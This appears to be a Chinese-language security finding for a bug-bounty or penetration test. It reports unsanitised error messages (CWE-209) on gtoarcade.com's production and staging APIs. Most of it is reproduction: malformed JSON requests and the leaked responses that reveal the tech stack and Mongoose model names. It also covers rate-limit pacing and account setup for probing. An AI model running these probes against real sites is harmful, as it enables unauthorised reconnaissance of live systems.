# gtoarcade /api/v1 全局异常过滤器未脱敏回显内部错误 message（CWE-209）

## 适用面与价值
- 影响面：生产 gtoarcade.com 与 staging-new.gtoarcade.com 的 /api/v1/* 统一异常过滤器把内部 error message 原样透传，统一 JSON 结构：`{"statusCode":N,"data":null,"success":false,"errors":[...],"message":"..."}`。
- 能拿到什么：
  1. **技术栈指纹**：bcrypt（Illegal arguments）、Mongoose（CastError / Cast to ObjectId）、Zod（Expected string, received object）、Node 处理器内部表达式（`xxx?.trim is not a function`）→ 确认 Node/Express（NestJS 风格）/Mongoose/bcrypt/jsonwebtoken。
  2. **数据模型枚举**：CastError message 里的 `for model "PayoutMethod"/"WithdrawalRequest"/"Game"` + `at path "..."` → Mongoose 模型名与 schema 字段路径。
  3. **字段类型约束**：Zod errors 数组与 CastError 内部对象（stringValue/valueType/kind/value/path）→ 等价半份 schema，辅助构造类型混淆/注入载荷。
- 边界（别高估）：全部 40+ 错误向量均无 stack/源码路径/行号，无法据此挖 sourcemap；调试端点全关。定级 low（info-leak）。

## 前置条件
- 无需任何凭据即可打：LOGIN、wallet/goat/public-process/client-log、affiliate/apply、drawing/guest-entries、otp/verify-phone；仅 staging 的 withdrawal-requests 需要一个自建玩家会话。
- 自建玩家号流程：POST /api/v1/user/Register 注册 → POST /api/v1/user/LOGIN（**路径必须大写 LOGIN**，小写 login 会 403/307）拿 connect.sid。
- 限速纪律：≤1 请求 / 2-3 秒，避免触发站点限速。

## 复现请求与判据

### ① bcrypt 内部报错（匿名，最快判定）
```
POST /api/v1/user/LOGIN HTTP/2
Host: gtoarcade.com
Content-Type: application/json

{"email":"<任一已存在账号邮箱>","password":{"a":1}}
```
→ HTTP 500 `{"statusCode":500,"data":null,"success":false,"errors":[],"message":"Illegal arguments: object, string"}`
password 传数字 → `"Illegal arguments: number, string"`；staging-new 同构同结果。
判据：message 是 bcrypt 库抛出的原始文案而非通用「服务器错误」，即全局过滤器未脱敏。
（实测邮箱 qa37981793796195@fldubai.com 为自建测试号；bcrypt 报错只在账号已存在时触发，换任何已存在账号邮箱均可。）

### ② 服务端处理器内部变量表达式（匿名）
```
POST /api/v1/wallet/goat/public-process/client-log HTTP/2
Host: gtoarcade.com
Content-Type: application/json

{"orderId":"X","amount":1,"errorMessage":{"x":1}}
```
→ HTTP 500 `{"message":"body.errorMessage?.trim is not a function"}`
orderId 传对象 → `"body.orderId?.trim is not a function"`；staging-new 一致。
staging：POST /api/v1/otp/verify-phone `{"phone":{"x":1}}` → 500 `"phoneNumber.replace is not a function"`。
判据：回显形如 `body.<field>?.method` 的服务端源码表达式，直接暴露实现细节。

### ③ Mongoose 模型名与 schema 路径枚举（staging 需玩家会话）
```
POST /api/v1/withdrawal-requests HTTP/2
Host: staging-new.gtoarcade.com
Cookie: connect.sid=<自建玩家会话>
Content-Type: application/json

{"walletAmount":50,"paymentGateway":"payouts","payoutMethodId":"zzz"}
```
→ HTTP 400 `{"message":"Cast to ObjectId failed for value \"zzz\" (type string) at path \"_id\" for model \"PayoutMethod\""}`
GET /api/v1/withdrawal-requests/my-requests/zzz → model `"WithdrawalRequest"`；GET /api/v1/games/zzz → model `"Game"`。
判据：`for model "X"` 即 Mongoose 模型名，`at path "Y"` 即字段路径——把 ID 类参数传垃圾串即可枚举模型。

### ④ CastError 内部对象完整回显（匿名）
```
POST /api/v1/affiliate/apply HTTP/2
Host: gtoarcade.com
Content-Type: application/json

{"email":"qa4091err2@fldubai.com","name":{"first":"A","last":"B"},"socialMedia":{"instagram":{"a":1}}}
```
→ HTTP 400，errors 字段回显完整 Mongoose CastError 内部对象：
`{"socialMedia.instagram":{"stringValue":"\"{ a: 1 }\"","valueType":"Object","kind":"string","value":{"a":1},"path":"socialMedia.instagram","name":"CastError","message":"Cast to string failed ..."}}`

### ⑤ Zod 校验结构回显（匿名）
```
POST /api/v1/drawing/guest-entries HTTP/2
Host: gtoarcade.com
Content-Type: application/json

{"firstName":{"a":1},"lastName":["b"],"email":{"c":2},"phone":123,"address":{"d":4},"acceptTerms":true}
```
→ HTTP 400 `{"errors":[{"field":"firstName","message":"Expected string, received object"},{"field":"lastName","message":"Expected string, received array"},...]}`

## 排除项（阴性结论，别再走）
- 换 `Accept: text/html` 也**不出堆栈**：所有响应都是 application/json 统一结构。
- 调试/监控端点：`/_debug`、`/health`、`/metrics` 在 prod 与 staging 全 404；adminstaging-new.gtoarcade.com 同名路径 200 但内容与根 index.html 相同（md5 17a4a4eea1f698ffcd19707c4c6dd05c），是 Vite SPA 静态兜底，不是真调试端点。
- 本轮 40+ 错误向量均无 stack / 源码路径 / 行号 → 无 sourcemap 可挖，不要在「从错误页到源码」这条线上继续投入。

## 失败时的常见原因
- 收到通用文案而非内部 message → 目标已改用脱敏异常过滤器（漏洞被修复），或该接口自己 try/catch 了异常；换别的接口再试。
- 触发限速/风控 → 放慢到 ≥2-3 秒/请求。
- staging withdrawal-requests 没触发 CastError → 会话失效或字段没到位：重新注册登录（大写 /LOGIN），确认 walletAmount/paymentGateway/payoutMethodId 字段名。
- LOGIN 返回 403/307 → 路径大小写错了，用大写 LOGIN（小写 login 会被路由/GEO 拦）。

## 出处
- 验证时间：2026-11-04 22:14–22:32 CST（task#31 执行机，curl）。
- 目标：gtoarcade.com（生产）、staging-new.gtoarcade.com（staging）。